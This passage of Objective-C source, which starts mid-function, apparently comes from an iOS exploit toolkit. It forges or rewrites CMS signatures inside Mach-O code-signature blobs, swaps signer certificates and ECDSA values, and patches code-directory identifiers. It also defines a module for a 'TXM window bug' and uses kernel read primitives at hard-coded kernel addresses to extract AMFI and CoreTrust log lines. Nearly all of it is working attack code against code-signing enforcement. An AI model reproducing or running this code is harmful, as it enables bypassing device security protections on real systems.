                int u2m = (sigMode == 11) ? 1 : ((sigMode == 12) ? 2 : 4);
                ok = kp256_kptx_p256_ecdsa_small_u2_sign(zmod, u2m, r32, s32);
            }
            if (!ok) return nil;
            intR = KPXT4DerMakeBigInt(r32, 32);
            intS = KPXT4DerMakeBigInt(s32, 32);
        } else {
            intR = KPXT4DerMakeBigInt(zmod, 32);
            intS = intR;
        }
    } else {
        uint8_t oneB = 1;
        intR = KPXT4DerMakeBigInt(&oneB, 1);
        intS = intR;
    }
    if (!intR || !intS) return nil;
    NSMutableData *rsBody = [NSMutableData dataWithData:intR];
    [rsBody appendData:intS];
    NSData *sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rsBody.bytes, rsBody.length);
    NSData *sigOctet = KPDerMakeTLV(0x04, (const uint8_t *)sigSeq.bytes, sigSeq.length);

    NSMutableData *siBody = [NSMutableData data];
    if (keepOrigSID) {
        for (NSUInteger i = 0; i < siCh.count; i++) {
            NSRange r = [siCh[i] rangeValue];
            if ((NSInteger)i == sigChildIdx) {
                [siBody appendData:sigOctet];
            } else {
                [siBody appendBytes:b + r.location length:r.length];
            }
        }
    } else {
        NSData *issTLV = scd[@"issuer"];
        NSData *serTLV = scd[@"serial"];
        NSMutableData *sidBody = [NSMutableData dataWithData:issTLV];
        [sidBody appendData:serTLV];
        NSData *newSID = KPDerMakeTLV(0x30, (const uint8_t *)sidBody.bytes, sidBody.length);

        [siBody appendData:verTLV];
        [siBody appendData:newSID];
        [siBody appendData:origDigAlgTLV];
        if (signedAttrsTLV) [siBody appendData:signedAttrsTLV];
        [siBody appendData:sigAlgTLV];
        [siBody appendData:sigOctet];
    }
    NSData *newSI = KPDerMakeTLV(0x30, (const uint8_t *)siBody.bytes, siBody.length);
    NSData *newSignerInfos = KPDerMakeTLV(0x31, (const uint8_t *)newSI.bytes, newSI.length);

    NSMutableArray<NSData *> *certList = [NSMutableArray array];
    [certList addObject:signerCertDER];
    if (middleCerts.count) [certList addObjectsFromArray:middleCerts];
    if (appendOrigCerts) [certList addObjectsFromArray:origG];
    NSMutableData *certsBody = [NSMutableData data];
    for (NSData *c in certList) [certsBody appendData:c];
    NSData *certsA0 = KPDerMakeTLV(0xa0, (const uint8_t *)certsBody.bytes, certsBody.length);

    NSMutableData *sdBody = [NSMutableData data];
    BOOL replacedCerts = NO;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        NSRange r = [sdCh[i] rangeValue];
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (keepOrigSID && keepOrigCerts) {
            if ((NSInteger)i == siIdx) [sdBody appendData:newSignerInfos];
            else [sdBody appendBytes:b + r.location length:r.length];
        } else if (sp.tag == 0xa0 && !replacedCerts) {
            [sdBody appendData:certsA0];
            replacedCerts = YES;
        } else if ((NSInteger)i == siIdx) {
            if (!replacedCerts) {
                [sdBody appendData:certsA0];
                replacedCerts = YES;
            }
            [sdBody appendData:newSignerInfos];
        } else {
            [sdBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!replacedCerts && !(keepOrigSID && keepOrigCerts)) [sdBody appendData:certsA0];
    NSData *newSD = KPDerMakeTLV(0x30, (const uint8_t *)sdBody.bytes, sdBody.length);
    NSData *newA0 = KPDerMakeTLV(0xa0, (const uint8_t *)newSD.bytes, newSD.length);

    NSMutableArray<NSValue *> *rootCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, rootCh)) return nil;
    NSMutableData *ciBody = [NSMutableData data];
    BOOL ciReplaced = NO;
    for (NSValue *v in rootCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !ciReplaced) {
            [ciBody appendData:newA0];
            ciReplaced = YES;
        } else {
            [ciBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!ciReplaced) [ciBody appendData:newA0];
    return KPDerMakeTLV(0x30, (const uint8_t *)ciBody.bytes, ciBody.length);
}

static NSData *KPXT6BuildECSignerCMS(NSData *origCMS, NSData *signerCertDER, NSArray<NSData *> *middleCerts,
                                    BOOL appendOrigCerts, int zMode, NSData *contentForZ1, BOOL isTrig) {
    return KPXT6BuildECSignerCMSMode(origCMS, signerCertDER, middleCerts, appendOrigCerts, zMode, contentForZ1, isTrig, 0, NO, NO);
}

static NSData *KPXT6PatchMachoCSRegion(NSData *origMacho, NSData *newSB, uint32_t dataOffAbs, uint32_t dataSize, BOOL *okOut) {
    if (okOut) *okOut = NO;
    if (!origMacho || !newSB || newSB.length > dataSize) return nil;
    if ((uint64_t)dataOffAbs + dataSize > origMacho.length) return nil;
    NSMutableData *m = [origMacho mutableCopy];
    if (newSB.length) memcpy((uint8_t *)m.mutableBytes + dataOffAbs, newSB.bytes, newSB.length);
    size_t padLen = dataSize - newSB.length;
    if (padLen) memset((uint8_t *)m.mutableBytes + dataOffAbs + newSB.length, 0, padLen);
    if (okOut) *okOut = YES;
    return m;
}

static NSString *KPXT6SelfCheckECMS(NSData *cms, NSData *wantSignerCert, NSUInteger expectedCertCount, NSData **outEContent) {
    (void)wantSignerCert;
    NSMutableArray<NSData *> *g = nil;
    NSData *ec = nil;
    if (!cms.length || !KPXTExtractGenuineCertsAndUUID(cms, &g, nil, &ec)) {
        return @"parse-back failed";
    }
    if (g.count != expectedCertCount) {
        return [NSString stringWithFormat:@"cert count %lu != %lu", (unsigned long)g.count, (unsigned long)expectedCertCount];
    }
    NSInteger sidTag = 0;
    NSInteger idx = KPXT4FindSignerIndex(cms, g, &sidTag, nil);
    if (idx != 0 || sidTag != 0x30) {
        return [NSString stringWithFormat:@"signerIdx=%ld sidTag=0x%lx (want idx=0 tag=0x30)", (long)idx, (long)sidTag];
    }
    if (outEContent) *outEContent = ec;
    return nil;
}

static NSData *KPXT6ReplaceSlotInPlace(NSData *origSB, uint32_t slotType, NSData *newBlob,
                                       uint32_t *outSlotOff, uint32_t *outSlotOrigLen) {
    if (!origSB || !newBlob.length || newBlob.length < 8) return nil;
    const uint8_t *b = (const uint8_t *)origSB.bytes;
    size_t n = origSB.length;
    if (n < 12 || KPXT6BE32(b) != 0xfade0cc0) return nil;
    uint32_t count = KPXT6BE32(b + 8);
    if (count == 0 || count > 512 || 12 + (uint64_t)count * 8 > n) return nil;
    for (uint32_t i = 0; i < count; i++) {
        uint32_t t = KPXT6BE32(b + 12 + i * 8);
        uint32_t off = KPXT6BE32(b + 12 + i * 8 + 4);
        if ((uint64_t)off + 8 > n) continue;
        uint32_t blen = KPXT6BE32(b + off + 4);
        if (blen < 8 || (uint64_t)off + blen > n) continue;
        if (t == slotType) {
            if (newBlob.length > blen) return nil;
            NSMutableData *out = [origSB mutableCopy];
            uint8_t *p = (uint8_t *)out.mutableBytes + off;
            memcpy(p, newBlob.bytes, newBlob.length);
            size_t pad = blen - newBlob.length;
            if (pad) memset(p + newBlob.length, 0, pad);
            if (outSlotOff) *outSlotOff = off;
            if (outSlotOrigLen) *outSlotOrigLen = blen;
            return out;
        }
    }
    return nil;
}

static NSData *KPXT6MachoWithCSBlob(NSData *srcMacho, NSData *origSB, uint32_t csDataOff, uint32_t csDataSize, NSData *cms, NSUInteger *outWrapLen) {
    if (!cms || !cms.length) {
        if (outWrapLen) *outWrapLen = 0;
        return nil;
    }
    NSData *wrap = KPXT6MakeBlobWrapper(cms);
    if (outWrapLen) *outWrapLen = wrap.length;
    NSData *sb = KPXT6ReplaceSlotInPlace(origSB, 0x10000, wrap, NULL, NULL);
    if (!sb) return nil;
    BOOL mok = NO;
    NSData *m = KPXT6PatchMachoCSRegion(srcMacho, sb, csDataOff, csDataSize, &mok);
    return (mok && m) ? m : nil;
}

static NSData *KPXT6PatchCodeDirIdentSameLen(NSData *srcMacho, uint32_t csDataOff, NSString *newIdent, NSString **outOldIdent) {
    NSData *sb = [srcMacho subdataWithRange:NSMakeRange(csDataOff, 0)];
    (void)sb;
    // Need t=0 blob offset inside superblob; parse index of superblob in macho
    const uint8_t *mb = (const uint8_t *)srcMacho.bytes;
    size_t mn = srcMacho.length;
    if ((uint64_t)csDataOff + 12 > mn) return nil;
    const uint8_t *sbB = mb + csDataOff;
    if (KPXT6BE32(sbB) != 0xfade0cc0) return nil;
    uint32_t count = KPXT6BE32(sbB + 8);
    if (count == 0 || count > 512) return nil;
    uint32_t offT0 = 0;
    BOOL found = NO;
    for (uint32_t i = 0; i < count; i++) {
        if ((uint64_t)csDataOff + 12 + (i + 1) * 8 > mn) return nil;
        if (KPXT6BE32(sbB + 12 + i * 8) == 0) {
            offT0 = KPXT6BE32(sbB + 12 + i * 8 + 4);
            found = YES;
            break;
        }
    }
    if (!found) return nil;
    uint64_t cdAbs = (uint64_t)csDataOff + offT0;
    if (cdAbs + 0x70 > mn) return nil;
    const uint8_t *cd = mb + cdAbs;
    if (KPXT6BE32(cd) != 0xfade0c02) return nil;
    uint32_t cdLen = KPXT6BE32(cd + 4);
    if ((uint64_t)cdAbs + cdLen > mn || cdLen < 0x40) return nil;
    uint32_t identOff = KPXT6BE32(cd + 0x14);
    if (identOff >= cdLen) return nil;
    const uint8_t *idp = cd + identOff;
    size_t avail = cdLen - identOff;
    size_t L = 0;
    while (L < avail && idp[L] != 0) L++;
    if (L == avail || L < 8 || L > 200) return nil;
    NSString *oldStr = [[NSString alloc] initWithBytes:idp length:L encoding:NSUTF8StringEncoding] ?: @"?";
    if (outOldIdent) *outOldIdent = oldStr;
    const char *ni = newIdent.UTF8String;
    if (!ni || strlen(ni) != L) return nil;
    NSMutableData *out = [srcMacho mutableCopy];
    memcpy((uint8_t *)out.mutableBytes + cdAbs + identOff, ni, L);
    return out;
}

#pragma mark v4 sequential TXM executor module

@interface KPTXMWindowBugModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end



static const char *KPXT_SkipQual(const char *t) {
    if (!t) return "";
    while (*t && (*t == 'r' || *t == 'n' || *t == 'N' || *t == 'o' || *t == 'O' || *t == 'V')) t++;
    return t;
}

static NSString *KPXT_SelArgLabel(NSString *selName, NSUInteger argIdx) {
    if (!selName) return @"";
    NSArray<NSString *> *parts = [selName componentsSeparatedByString:@":"];
    if (argIdx < parts.count) return parts[argIdx].lowercaseString ?: @"";
    return @"";
}

static NSString *KPXT_NSErrorShort(NSError *err) {
    if (!err) return @"none";
    @try {
        return [NSString stringWithFormat:@"%@(%ld):%@", err.domain ?: @"?", (long)err.code, err.localizedDescription ?: @""];
    } @catch (...) {
        return @"<err fmt exc>";
    }
}

// Generic NSInvocation caller with correct NSError** out-pointer handling and type-driven argument filling.
static id KPXT_InvokeFlexible(id target, SEL sel, id urlObj, BOOL passURL, NSUInteger intArgVal, double dblArgVal, id posObj, NSError **outErr) {
    if (outErr) *outErr = nil;
    if (!target || !sel || ![target respondsToSelector:sel]) {
        if (outErr) *outErr = [NSError errorWithDomain:@"KPCall" code:-1 userInfo:@{NSLocalizedDescriptionKey: @"target nil or sel missing"}];
        return nil;
    }
    NSMethodSignature *sig = [target methodSignatureForSelector:sel];
    if (!sig) return nil;
    NSUInteger nargs = [sig numberOfArguments];
    if (nargs < 2 || nargs > 10) return nil;

    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setSelector:sel];
    [inv setTarget:target];

    NSString *selName = NSStringFromSelector(sel) ?: @"";
    uintptr_t rawBufs[10];
    memset(rawBufs, 0, sizeof(rawBufs));
    BOOL urlUsed = NO;
    NSUInteger lastErrBufIdx = (NSUInteger)-1;

    for (NSUInteger i = 2; i < nargs; i++) {
        const char *t = KPXT_SkipQual([sig getArgumentTypeAtIndex:i]);
        NSString *lbl = KPXT_SelArgLabel(selName, i - 2);
        NSUInteger bufIdx = i < 10 ? i : 0;

        if (t[0] == '^') {
            void *pp = (void *)&rawBufs[bufIdx];
            [inv setArgument:&pp atIndex:i];
            const char *pt = KPXT_SkipQual(t + 1);
            if (pt[0] == '@' || [lbl containsString:@"error"]) lastErrBufIdx = bufIdx;
        } else if (t[0] == '@' || t[0] == '#') {
            id val = nil;
            if ([lbl containsString:@"predicate"]) {
                val = nil;
            } else if ([lbl containsString:@"position"]) {
                val = posObj;
            } else if ([lbl containsString:@"url"] || [lbl containsString:@"archive"]) {
                val = urlObj;
                urlUsed = YES;
            } else if ([lbl containsString:@"date"] && [urlObj isKindOfClass:NSDate.class]) {
                val = urlObj;
            } else if (passURL && !urlUsed && urlObj) {
                val = urlObj;
                urlUsed = YES;
            } else {
                val = nil;
            }
            [inv setArgument:&val atIndex:i];
        } else if (t[0] == 'd') {
            double dv = dblArgVal;
            [inv setArgument:&dv atIndex:i];
        } else if (t[0] == 'f') {
            float fv = (float)dblArgVal;
            [inv setArgument:&fv atIndex:i];
        } else if (t[0] == 'B' || t[0] == 'c' || t[0] == 'C') {
            uint8_t bv = (uint8_t)intArgVal;
            [inv setArgument:&bv atIndex:i];
        } else if (t[0] == '*') {
            const char *cp = "";
            [inv setArgument:&cp atIndex:i];
        } else {
            NSUInteger iv = intArgVal;
            [inv setArgument:&iv atIndex:i];
        }
    }

    @try {
        [inv invoke];
    } @catch (NSException *ex) {
        if (outErr) *outErr = [NSError errorWithDomain:@"KPExc" code:1 userInfo:@{NSLocalizedDescriptionKey: ex.reason ?: @"?"}];
        return nil;
    }

    if (outErr && lastErrBufIdx != (NSUInteger)-1) {
        void *rawp = (void *)rawBufs[lastErrBufIdx];
        if (rawp) {
            NSError *eo = (__bridge NSError *)rawp;
            *outErr = eo;
        }
    }

    const char *rt = KPXT_SkipQual([sig methodReturnType]);
    if (rt[0] != '@' && rt[0] != '#') return nil;
    __unsafe_unretained id ro = nil;
    if ([sig methodReturnLength] >= sizeof(void *)) [inv getReturnValue:&ro];
    id result = ro;
    return result;
}

static NSArray<NSString *> *KPXT_MethodSels(Class cls, BOOL includeSuper, BOOL classMethods) {
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    Class cur = classMethods ? object_getClass(cls) : cls;
    int depth = 0;
    while (cur && (depth++ < (includeSuper ? 5 : 1))) {
        unsigned int cnt = 0;
        Method *ml = class_copyMethodList(cur, &cnt);
        if (ml) {
            for (unsigned int i = 0; i < cnt; i++) {
                NSString *sn = NSStringFromSelector(method_getName(ml[i]));
                if (sn && ![seen containsObject:sn]) {
                    [seen addObject:sn];
                    [out addObject:sn];
                }
            }
            free(ml);
        }
        if (!includeSuper) break;
        cur = class_getSuperclass(cur);
        if (classMethods && cur == object_getClass(NSObject.class)) break;
    }
    return out;
}

static void KPXT6FlushBuf(NSMutableString *buf) {
    if (buf && buf.length) {
        KPXT4WriteTraceSync(buf);
        [buf setString:@""];
    }
}
typedef struct {
    uint64_t msgP, dataP;
    uint32_t size, wIdx;
    BOOL ok;
} KPXT6KMsgRing;

static BOOL KPXT6KMsgReadInfo(KPXT6KMsgRing *out, uint64_t slide) {
    if (!out) return NO;
    memset(out, 0, sizeof(*out));
    uint64_t gVA = 0xfffffff00b2ee748ULL + slide;
    uint64_t msgP = KPRReadKObjPtr(gVA);
    uint32_t size = 0, wIdx = 0;
    uint64_t dataP = 0;
    if (msgP) {
        KPRRead32(msgP + 4, &size);
        KPRRead32(msgP + 8, &wIdx);
        dataP = KPRReadKObjPtr(msgP + 0x10);
    }
    if (msgP && dataP && size >= 1024 && size <= 0x1000000) {
        if (wIdx >= size) wIdx = wIdx % size;
        out->msgP = msgP; out->dataP = dataP; out->size = size; out->wIdx = wIdx; out->ok = YES;
        return YES;
    }
    return NO;
}

static NSData *KPXT6KMsgReadSlice(uint64_t dataP, uint32_t size, uint32_t startIdx, uint32_t len) {
    if (!dataP || !size || !len) return [NSData data];
    if (len > size) len = size;
    startIdx = startIdx % size;
    uint8_t *tmp = (uint8_t *)malloc(len);
    if (!tmp) return nil;
    uint32_t first = MIN(len, size - startIdx);
    uint32_t second = len - first;
    BOOL ok1 = KPRReadBuf(dataP + startIdx, tmp, first);
    BOOL ok2 = second ? KPRReadBuf(dataP, tmp + first, second) : YES;
    NSData *out = (ok1 && ok2) ? [NSData dataWithBytes:tmp length:len] : nil;
    free(tmp);
    return out;
}

static NSString *KPXT6KMsgCleanText(NSData *raw) {
    if (!raw.length) return @"";
    const uint8_t *b = (const uint8_t *)raw.bytes;
    uint8_t *dst = (uint8_t *)malloc(raw.length + 1);
    if (!dst) return nil;
    size_t n = 0;
    for (size_t i = 0; i < raw.length; i++) {
        uint8_t c = b[i];
        if (c == '\n') { dst[n++] = c; continue; }
        if (c >= 0x20 && c <= 0x7e) dst[n++] = c;
    }
    NSString *s = [[NSString alloc] initWithBytes:dst length:n encoding:NSASCIIStringEncoding];
    free(dst);
    return [s stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet] ?: @"";
}

static BOOL KPXT6LineIsAMFI(NSString *ln) {
    if (!ln.length) return NO;
    NSString *low = ln.lowercaseString;
    return [low containsString:@"amfi"] || [low containsString:@"trustcache"] ||
           [low containsString:@"coretrust"] || [low containsString:@"code sign"] ||
           [low containsString:@"codesign"] || [low containsString:@"cms"] ||
           [low containsString:@"l<4"] || [low containsString:@"ecdsa"] ||
           [low containsString:@"ctamfi"];
}

typedef struct {
    uint64_t dataP;
    uint32_t size, wOff, avail;
    BOOL ok;
} KPXT6CRing;

static BOOL KPXT6CRingRead(KPXT6CRing *out, uint64_t slide) {
    if (!out) return NO;
    memset(out, 0, sizeof(*out));
    uint64_t baseVA = 0xfffffff00b391a40ULL + slide;
    uint64_t dataP = KPRReadKObjPtr(baseVA + 0x00);
    uint32_t size = 0, avail = 0;
    if (!KPRRead32(baseVA + 0x08, &size)) return NO;
    KPRRead32(baseVA + 0x0c, &avail);
    if (!dataP || size < 1024 || size > 0x100000) return NO;
    uint64_t wPtr = KPRReadKObjPtr(baseVA + 0x18);
    uint32_t wOff = 0;
    if (wPtr && wPtr >= dataP && wPtr <= dataP + size) {
        wOff = (uint32_t)(wPtr - dataP);
        if (wOff >= size) wOff %= size;
    } else {
        uint64_t rPtr = KPRReadKObjPtr(baseVA + 0x20);
        if (!rPtr || rPtr < dataP || rPtr > dataP + size) return NO;
        uint32_t rOff = (uint32_t)(rPtr - dataP);
        wOff = (uint32_t)(((uint64_t)rOff + (uint64_t)avail) % size);
    }
    out->dataP = dataP; out->size = size; out->wOff = wOff; out->avail = avail; out->ok = YES;
    return YES;
}

static NSString *KPXT6CRingDelta(const KPXT6CRing *a, const KPXT6CRing *b, uint32_t *outBytes) {
    if (outBytes) *outBytes = 0;
    if (!a || !b || !a->ok || !b->ok || a->dataP != b->dataP || a->size != b->size) return nil;
    uint32_t size = b->size;
    uint32_t s0 = a->wOff, s1 = b->wOff;
    if (s0 == s1) return @"";
    uint32_t dlen = (s1 > s0) ? (s1 - s0) : ((size - s0) + s1);
    NSData *raw = KPXT6KMsgReadSlice(b->dataP, size, s0, dlen);
    if (!raw) return nil;
    if (outBytes) *outBytes = dlen;
    return KPXT6KMsgCleanText(raw);
}

static NSString *KPXT6ExtractAMFILines(NSString *txt, NSUInteger maxLines) {
    if (!txt.length || !maxLines) return @"";
    NSArray<NSString *> *lines = [txt componentsSeparatedByString:@"\n"];
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSString *ln in lines) {
        NSString *t = [ln stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
        if (!t.length) continue;
        if (KPXT6LineIsAMFI(t)) {
            if (t.length > 420) t = [t substringToIndex:420];
            [out addObject:t];
            if (out.count >= maxLines) break;
        }
    }
    return [out componentsJoinedByString:@"\n"];
}

static NSString *KPXT6KMsgFilterNoise(NSString *txt, NSUInteger *outFiltered) {
    if (outFiltered) *outFiltered = 0;
    if (!txt.length) return @"";
    NSArray<NSString *> *lines = [txt componentsSeparatedByString:@"\n"];
    NSMutableArray<NSString *> *kept = [NSMutableArray arrayWithCapacity:lines.count];
    NSUInteger dropped = 0;
    for (NSString *ln in lines) {
        NSString *t = [ln stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
        if (!t.length) continue;
        BOOL isAne = [t hasPrefix:@"ANE0:"] || [t hasPrefix:@"--"] ||
                     [t containsString:@"ANE_UserClient"] ||
                     [t containsString:@"ANECompiler"] ||
                     [t containsString:@"ANEScheduler"] ||
                     [t containsString:@"IObind "] ||
                     [t containsString:@"coremlc"] ||
                     [t containsString:@"colorOperationGraph"] ||
                     [t containsString:@"populateAllIOBinds"] ||
                     [t containsString:@"dartAddress"] ||
                     [t containsString:@"VnodeAllocation"] ||
                     [t containsString:@"newUserClient"] ||
                     [t containsString:@"traved:"] ||
                     [t containsString:@"planar"] ||
                     [t containsString:@"operationGraph"];
        if (KPXT6LineIsAMFI(t)) {
            [kept addObject:ln];
        } else if (isAne) {
            dropped++;
        } else {
            [kept addObject:ln];
        }
    }
    if (outFiltered) *outFiltered = dropped;
    return [kept componentsJoinedByString:@"\n"];
}

static NSString *KPXT6KMsgDelta(const KPXT6KMsgRing *a, const KPXT6KMsgRing *b, uint32_t *outBytes) {
    if (outBytes) *outBytes = 0;
    if (!a || !b || !a->ok || !b->ok || a->dataP != b->dataP || a->size != b->size) return nil;
    uint32_t size = b->size;
    uint32_t s0 = a->wIdx, s1 = b->wIdx;
    if (s0 == s1) return @"";
    uint32_t dlen = (s1 > s0) ? (s1 - s0) : ((size - s0) + s1);
    uint32_t cap = size;
    if (dlen > cap) {
        s0 = (s1 + size - cap) % size;
        dlen = cap;
    }
    if (outBytes) *outBytes = dlen;
    NSData *raw = KPXT6KMsgReadSlice(b->dataP, size, s0, dlen);
    if (!raw) return nil;
    return KPXT6KMsgCleanText(raw);
}
static NSString *KPXT6MsgbufDelta(NSString *prevSnap, NSString *curSnap) {
    if (!curSnap.length) return @"(msgbuf unavailable)";
    NSString *newPart = nil;
    NSString *trimPrev = [prevSnap stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    if (trimPrev.length >= 16) {
        NSUInteger alen = MIN((NSUInteger)64, trimPrev.length);
        NSString *anchor = [trimPrev substringFromIndex:trimPrev.length - alen];
        NSRange r = [curSnap rangeOfString:anchor options:NSBackwardsSearch];
        if (r.location != NSNotFound && r.location + r.length <= curSnap.length) {
            newPart = [curSnap substringFromIndex:r.location + r.length];
        }
    }
    if (!newPart) {
        NSUInteger start = curSnap.length > 1500 ? curSnap.length - 1500 : 0;
        newPart = [NSString stringWithFormat:@"(no-anchor tail) %@", [curSnap substringFromIndex:start]];
    }
    newPart = [newPart stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    if (!newPart.length) return @"(no new kernel lines)";
    if (newPart.length > 3500) {
        newPart = [@"...(tail) " stringByAppendingString:[newPart substringFromIndex:newPart.length - 3450]];
    }
    return newPart;
}

typedef struct {
    int kind;          // 0 = id obj, 1 = raw pointer value (uintptr_t), 2 = NSUInteger int value, 3 = double value, 4 = NSError** out buffer
    id obj;
    uintptr_t raw;
    double dval;
} KPXTArgSpec;

static id KPXT_InvokeArgs(id target, SEL sel, const KPXTArgSpec *args, NSUInteger nArgs, uintptr_t *outRetRaw, NSError **outErr) {
    if (outRetRaw) *outRetRaw = 0;
    if (outErr) *outErr = nil;
    if (!target || !sel || ![target respondsToSelector:sel]) {
        if (outErr) *outErr = [NSError errorWithDomain:@"KPCall" code:-1 userInfo:@{NSLocalizedDescriptionKey: @"target nil or sel missing"}];
        return nil;
    }
    NSMethodSignature *sig = [target methodSignatureForSelector:sel];
    if (!sig || [sig numberOfArguments] != nArgs + 2) {
        if (outErr) *outErr = [NSError errorWithDomain:@"KPCall" code:-2 userInfo:@{NSLocalizedDescriptionKey: [NSString stringWithFormat:@"nargs mismatch sig=%lu want=%lu", (unsigned long)(sig ? [sig numberOfArguments] : 0), (unsigned long)(nArgs + 2)]}];
        return nil;
    }
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setSelector:sel];
    [inv setTarget:target];

    uintptr_t outBuf[10];
    memset(outBuf, 0, sizeof(outBuf));
    NSInteger firstOutSlot = -1;

    for (NSUInteger i = 0; i < nArgs; i++) {
        NSUInteger idx = i + 2;
        int k = args[i].kind;
        if (k == 0) {
            id v = args[i].obj;
            [inv setArgument:&v atIndex:idx];
        } else if (k == 1) {
            uintptr_t rv = args[i].raw;
            [inv setArgument:&rv atIndex:idx];
        } else if (k == 2) {
            NSUInteger iv = (NSUInteger)args[i].raw;
            [inv setArgument:&iv atIndex:idx];
        } else if (k == 3) {
            double dv = args[i].dval;
            [inv setArgument:&dv atIndex:idx];
        } else if (k == 4) {
            NSUInteger slot = i < 10 ? i : 0;
            void *pp = (void *)&outBuf[slot];
            [inv setArgument:&pp atIndex:idx];
            if (firstOutSlot < 0) firstOutSlot = (NSInteger)slot;
        }
    }

    @try {
        [inv invoke];
    } @catch (NSException *ex) {
        if (outErr) *outErr = [NSError errorWithDomain:@"KPExc" code:1 userInfo:@{NSLocalizedDescriptionKey: ex.reason ?: @"?"}];
        return nil;
    }

    if (outErr && firstOutSlot >= 0 && outBuf[firstOutSlot] != 0) {
        *outErr = (__bridge NSError *)(void *)outBuf[firstOutSlot];
    }

    const char *rt = KPXT_SkipQual([sig methodReturnType]);
    if (rt[0] == 'v') return nil;
    uintptr_t rraw = 0;
    if ([sig methodReturnLength] <= sizeof(uintptr_t)) {
        [inv getReturnValue:&rraw];
    } else {
        __unsafe_unretained id robj = nil;
        [inv getReturnValue:&robj];
        rraw = (uintptr_t)(__bridge void *)robj;
    }
    if (outRetRaw) *outRetRaw = rraw;
    if (rt[0] == '@' || rt[0] == '#') {
        return (__bridge id)(void *)rraw;
    }
    return nil;
}

static NSString *gKPTLastEnumFail = nil;
static NSArray<NSString *> *gKPTPredLines = nil;
static NSMutableArray<NSString *> *gKPTKernelAny = nil;
static NSMutableSet *gKPTPredLineSeen = nil;
static NSDictionary<NSString *, NSNumber *> *gKPTSubCounts = nil;
static NSDate *gKPTMatrixStartDate = nil;
static NSDate *gKPTMatrixEndDate = nil;
static double gKPTWinMinTRef = 0;
static double gKPTWinMaxTRef = 0;
static NSMutableArray<NSString *> *gKPTKernelMsgs = nil;
static NSMutableArray<NSString *> *gKPTAmfiProcMsgs = nil;

static void KPXT_RunNextObjEnumerator(id enObj, const char *convSym, CFAbsoluteTime deadline, NSUInteger capScan,
                                      NSString *label, NSMutableArray *matches, NSMutableSet *seenMsg,
                                      NSMutableArray *sampleMsgs, NSMutableArray *notes, NSUInteger *ioScannedTotal) {
    SEL selNextObj = NSSelectorFromString(@"nextObject");
    if (!enObj || ![enObj respondsToSelector:selNextObj]) {
        [notes addObject:[NSString stringWithFormat:@"nextObj %@ enObj nil/no nextObject", label]];
        return;
    }
    SEL selEventMsg = NSSelectorFromString(@"eventMessage");
    SEL selCompMsg = NSSelectorFromString(@"composedMessage");
    SEL selProc = NSSelectorFromString(@"process");
    SEL selSender = NSSelectorFromString(@"sender");
    SEL selDesc = NSSelectorFromString(@"description");

    static id (*gConvFn)(id) = NULL;
    static BOOL convInit = NO;
    if (!convInit) {
        convInit = YES;
        void *symp = dlsym(RTLD_DEFAULT, convSym);
        if (symp) gConvFn = (id (*)(id))symp;
    }

    NSUInteger scanned = 0, nonEmpty = 0, composeFail = 0, matchStart = matches.count;
    while (scanned < capScan && CFAbsoluteTimeGetCurrent() < deadline) {
        id entry = nil;
        @try {
            entry = ((id (*)(id, SEL))objc_msgSend)(enObj, selNextObj);
        } @catch (NSException *ex) {
            [notes addObject:[NSString stringWithFormat:@"nextObj %@ nextObject exc=%@", label, ex.reason ?: @"?"]];
            break;
        }
        if (!entry) break;
        scanned++;

        NSString *msgS = nil, *procS = @"", *sendS = @"";
        @try {
            if ([entry respondsToSelector:selProc]) {
                id p = ((id (*)(id, SEL))objc_msgSend)(entry, selProc);
                if ([p isKindOfClass:NSString.class]) procS = p;
            }
            if ([entry respondsToSelector:selEventMsg]) msgS = ((NSString *(*)(id, SEL))objc_msgSend)(entry, selEventMsg);
            if (![msgS isKindOfClass:NSString.class] || !msgS.length) {
                if ([entry respondsToSelector:selCompMsg]) msgS = ((NSString *(*)(id, SEL))objc_msgSend)(entry, selCompMsg);
            }
        } @catch (...) {}

        if (![msgS isKindOfClass:NSString.class] || !msgS.length) {
            if (gConvFn && ![entry respondsToSelector:selEventMsg]) {
                @try {
                    id conv = gConvFn(entry);
                    if (conv) {
                        entry = conv;
                        if ([entry respondsToSelector:selProc]) {
                            id p = ((id (*)(id, SEL))objc_msgSend)(entry, selProc);
                            if ([p isKindOfClass:NSString.class]) procS = p;
                        }
                        if ([entry respondsToSelector:selEventMsg]) msgS = ((NSString *(*)(id, SEL))objc_msgSend)(entry, selEventMsg);
                        if (![msgS isKindOfClass:NSString.class] || !msgS.length) {
                            if ([entry respondsToSelector:selCompMsg]) msgS = ((NSString *(*)(id, SEL))objc_msgSend)(entry, selCompMsg);
                        }
                    }
                } @catch (...) {}
            }
        }
        if (![msgS isKindOfClass:NSString.class] || !msgS.length) {
            @try {
                if ([entry respondsToSelector:selDesc]) msgS = ((NSString *(*)(id, SEL))objc_msgSend)(entry, selDesc);
            } @catch (...) {}
        }
        if (![msgS isKindOfClass:NSString.class] || !msgS.length) continue;
        nonEmpty++;
        if ([msgS containsString:@"<compose failure"]) composeFail++;
        NSString *procLow0 = procS.lowercaseString ?: @"";
